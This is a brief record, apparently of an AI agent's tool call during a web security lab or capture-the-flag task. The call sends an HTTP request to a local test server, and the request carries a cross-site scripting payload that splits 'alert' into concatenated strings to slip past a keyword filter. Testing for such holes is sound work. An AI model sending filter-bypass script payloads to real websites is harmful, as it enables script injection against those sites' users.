# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect payload reflected in HTML without 'alert' filter message","directly_call_identifier":"bypass_alert_with_concat","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\u003cimg src=x onerror=window['al'+'ert']('XSS')\u003e","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32796/page"}}
```

